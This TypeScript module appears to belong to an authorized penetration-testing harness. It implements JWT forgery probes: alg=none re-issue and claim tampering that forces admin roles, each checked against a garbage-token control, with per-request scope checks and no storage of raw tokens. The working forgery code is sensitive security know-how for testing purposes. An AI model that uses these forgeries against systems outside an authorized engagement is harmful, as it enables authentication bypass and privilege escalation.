import { createHash } from "node:crypto";
import { checkTarget, type Engagement } from "../../core/engagement";
import { observation } from "./types.js";
import type {
  NativeEgressTransport,
  NormalizedObservation,
  ProviderDriver,
  ProviderInvocation,
  ProviderParseResult,
} from "./types.js";
import type { ToolRequirement } from "./toolRegistry.js";
import { decodeJwt } from "./nativeJwt.js";

/**
 * Native JWT attack probes with a garbage-token control.
 *
 * Sends, against one endpoint: the original token (baseline), an
 * `alg=none` re-issue of the same claims with an empty signature, a
 * claim-tampered copy (elevation claims forced to admin values, original
 * signature retained), and a garbage token. An attack is "supported" only
 * when the forged token is accepted (2xx/3xx) while the garbage control is
 * rejected — acceptance of everything is a broken endpoint, not a JWT flaw,
 * and acceptance of nothing is a refusal. Raw token material never enters
 * observations or evidence; only labels, statuses, and body hashes do.
 */

const DEFAULT_MAX_BYTES = 256 * 1024;
const GARBAGE_TOKEN = "morpheus.invalid.garbage";
const ELEVATED_CLAIMS: Readonly<Record<string, string>> = {
  role: "admin",
  roles: "admin",
  permission: "admin",
  permissions: "admin",
  scope: "admin",
  is_admin: "true",
  admin: "true",
};

function stringArg(args: Record<string, unknown>, key: string): string {
  return typeof args[key] === "string" ? args[key].trim() : "";
}

function parseUrl(value: string, label: string): URL {
  let parsed: URL;
  try {
    parsed = new URL(value);
  } catch {
    throw new Error(`${label} must be a valid absolute http:// or https:// URL.`);
  }
  if (parsed.protocol !== "http:" && parsed.protocol !== "https:") {
    throw new Error(`${label} only allows http:// and https:// URLs.`);
  }
  if (parsed.username || parsed.password) {
    throw new Error(`${label} must not embed credentials; use a header instead.`);
  }
  return parsed;
}

function b64urlJson(value: unknown): string {
  return Buffer.from(JSON.stringify(value), "utf8").toString("base64url");
}

export interface ForgedTokens {
  noneAlg: string;
  tamperedClaims: string;
  elevatedClaims: string[];
}

/** Builds the forged variants from a decoded token. Pure and exported for tests. */
export function forgeJwtVariants(token: string): ForgedTokens {
  const decoded = decodeJwt(token);
  const header = { ...decoded.header, alg: "none" };
  delete (header as Record<string, unknown>).kid;
  const noneAlg = `${b64urlJson(header)}.${b64urlJson(decoded.claims)}.`;
  const claims: Record<string, unknown> = { ...decoded.claims };
  const elevated: string[] = [];
  for (const [claim, value] of Object.entries(ELEVATED_CLAIMS)) {
    if (claim in claims) {
      claims[claim] = claim === "is_admin" || claim === "admin" ? true : value;
      elevated.push(claim);
    }
  }
  if (elevated.length === 0) {
    claims.role = "admin";
    elevated.push("role(added)");
  }
  const signature = token.split(".")[2] ?? "";
  const tamperedClaims = `${b64urlJson(decoded.header)}.${b64urlJson(claims)}.${signature}`;
  return { noneAlg, tamperedClaims, elevatedClaims: elevated };
}

interface ProbeOutcome {
  status: number;
  bodySha256: string;
  elapsedMs: number;
}

/** GETs with a bearer token under per-request authorization; bound route wins. */
async function fetchWithToken(
  url: URL,
  token: string,
  engagement: Engagement,
  timeoutMs: number,
  maxBytes: number,
  signal?: AbortSignal,
  egress?: NativeEgressTransport,
): Promise<ProbeOutcome> {
  const decision = checkTarget(engagement, url.toString(), "GET");
  if (!decision.allowed) {
    throw new Error(`Scope denied for ${url.hostname}: ${decision.reason ?? "out of scope"}`);
  }
  const headers = { authorization: `Bearer ${token}`, accept: "application/json" };
  const started = Date.now();

  if (egress) {
    const routed = await egress.request({
      url: url.toString(),
      method: "GET",
      timeoutMs,
      maxBodyBytes: maxBytes,
      headers,
      ...(signal ? { signal } : {}),
    });
    return { status: routed.status, bodySha256: routed.bodySha256, elapsedMs: Date.now() - started };
  }

  const controller = new AbortController();
  const onAbort = () => controller.abort();
  signal?.addEventListener("abort", onAbort, { once: true });
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const response = await fetch(url.toString(), {
      method: "GET",
      redirect: "manual",
      signal: controller.signal,
      headers,
    });
    const raw = await response.text();
    return {
      status: response.status,
      bodySha256: createHash("sha256").update(raw).digest("hex"),
      elapsedMs: Date.now() - started,
    };
  } finally {
    clearTimeout(timer);
    signal?.removeEventListener("abort", onAbort);
  }
}

function accepted(status: number): boolean {
  return status >= 200 && status < 400;
}

export const jwtAttackDriver: ProviderDriver = {
  id: "native-jwt-attack",
  capability: "auth.jwt-attack",
  executable: "",
  parserVersion: "1",
  effects: ["read", "external", "authenticate"],
  displayName: "native JWT attack probes",
  schema: {
    type: "object",
    additionalProperties: false,
    properties: {
      url: {
        type: "string",
        minLength: 1,
        maxLength: 2048,
        description: "Absolute URL of an authenticated endpoint to probe with forged tokens (scope-checked per request).",
      },
      token: {
        type: "string",
        minLength: 8,
        maxLength: 8192,
        description: "A currently-valid JWT for a low-privilege identity. Raw value is used only to derive forgeries and is never persisted.",
      },
      timeoutMs: { type: "integer", minimum: 1000, maximum: 60000 },
      maxBytesPerFile: { type: "integer", minimum: 1024, maximum: 2_097_152 },
    },
    required: ["url", "token"],
  },
  requestCeiling: () => 4,
  build(args): ProviderInvocation {
    const url = parseUrl(stringArg(args, "url"), "url");
    if (!stringArg(args, "token")) throw new Error("token is required.");
    decodeJwt(stringArg(args, "token")); // rejects malformed tokens before any request
    return {
      argv: [],
      targets: [url.toString()],
      requests: 4,
      notes: ["baseline, alg=none forgery, claim-tampered forgery, garbage control; raw tokens are never persisted"],
    };
  },
  parse(): ProviderParseResult {
    // Unused: the native run returns its own result.
    return { observations: [], malformed: 0, notes: [] };
  },
  native: {
    async run({ args, engagement, signal, egress }): Promise<ProviderParseResult> {
      const url = parseUrl(stringArg(args, "url"), "url");
      const token = stringArg(args, "token");
      if (!token) throw new Error("token is required.");
      const forged = forgeJwtVariants(token);
      const timeoutMs = Math.min(60_000, Math.max(1_000, Number(args.timeoutMs ?? 15_000) || 15_000));
      const maxBytes = Math.min(
        2_097_152,
        Math.max(1024, Number(args.maxBytesPerFile ?? DEFAULT_MAX_BYTES) || DEFAULT_MAX_BYTES),
      );

      const baseline = await fetchWithToken(url, token, engagement, timeoutMs, maxBytes, signal, egress);
      const garbage = await fetchWithToken(url, GARBAGE_TOKEN, engagement, timeoutMs, maxBytes, signal, egress);
      const garbageRejected = !accepted(garbage.status);

      const probes: Array<Record<string, unknown>> = [];
      const observations: NormalizedObservation[] = [];
      const attacks: Array<{ label: string; token: string }> = [
        { label: "alg-none", token: forged.noneAlg },
        { label: "tampered-claims", token: forged.tamperedClaims },
      ];
      for (const [index, attack] of attacks.entries()) {
        const outcome = await fetchWithToken(url, attack.token, engagement, timeoutMs, maxBytes, signal, egress);
        const isAccepted = accepted(outcome.status);
        const supported = isAccepted && garbageRejected;
        const record = {
          label: attack.label,
          status: outcome.status,
          bodySha256: outcome.bodySha256,
          elapsedMs: outcome.elapsedMs,
          accepted: isAccepted,
          supported,
        };
        probes.push(record);
        observations.push(observation("jwt_attack_probe", url.toString(), {
          verdict: supported ? "supported" : "contradicted",
          baselineStatus: baseline.status,
          garbageControlStatus: garbage.status,
          garbageRejected,
          elevatedClaims: attack.label === "tampered-claims" ? forged.elevatedClaims : [],
          ...record,
        }, index));
      }

      const notes = [
        `baseline token status ${baseline.status}; garbage control status ${garbage.status} (${garbageRejected ? "rejected" : "accepted — endpoint appears to accept arbitrary credentials, so forge results are not attributable"})`,
        "raw token material was excluded from observations and evidence",
      ];
      return { observations, malformed: 0, notes };
    },
  },
};

/**
 * Native providers declare no executable. The executor branches on
 * `driver.native` and never resolves or spawns a binary for them.
 */
export const JWT_ATTACK_REQUIREMENT: ToolRequirement = {
  tool: "native-jwt-attack",
  executables: [],
  versionArgs: [],
  description: "In-process JWT forgery probes with garbage control; ships with the harness",
};
